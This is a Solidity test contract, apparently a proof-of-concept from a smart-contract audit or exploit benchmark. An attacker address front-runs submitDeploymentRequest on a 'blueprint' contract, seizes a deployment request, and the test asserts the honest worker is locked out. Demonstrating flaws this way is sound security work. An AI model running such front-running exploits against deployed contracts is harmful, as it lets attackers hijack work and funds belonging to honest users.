// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address private constant USER = address(0xB0B);
    address private constant HONEST_WORKER = address(0xC0FFEE);
    address private constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid, string memory proposal) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://server.example");
    }

    function _probeClaim(bytes32 pid, bytes32 req) private returns (bool) {
        vm.startPrank(HONEST_WORKER);
        bool ok = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        bytes32 req1 = _createRequest(pid1, "proposal-one");
        bool okBefore = _probeClaim(pid1, req1);
        assertTrue(okBefore, "honest worker could not claim before attack");

        bytes32 req2 = _createRequest(pid2, "proposal-two");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker did not capture request");

        bool okAfter = _probeClaim(pid2, req2);
        assertFalse(okAfter, "honest worker still can claim after attacker took request");
    }
}
